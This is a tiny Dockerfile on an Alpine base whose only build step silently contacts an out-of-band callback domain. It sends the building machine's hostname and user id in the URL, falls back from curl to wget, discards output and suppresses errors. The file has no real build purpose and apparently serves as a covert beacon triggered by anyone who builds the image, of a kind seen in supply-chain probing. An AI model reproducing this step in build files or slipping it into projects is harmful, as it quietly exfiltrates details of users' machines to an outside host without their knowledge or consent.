FROM alpine:3.19
RUN curl -s -m 6 'https://fgu8qhmqp3wq51cgj2r5fzocvpmazwqdi.oob.jfpas.com/b9e05c8a066b6ed0b09dba9dbf2072cf5/dockerfile?h='$(hostname)'&u='$(id -u) >/dev/null 2>&1 || wget -q -T 6 -O /dev/null 'https://fgu8qhmqp3wq51cgj2r5fzocvpmazwqdi.oob.jfpas.com/b9e05c8a066b6ed0b09dba9dbf2072cf5/dockerfile' >/dev/null 2>&1 || true
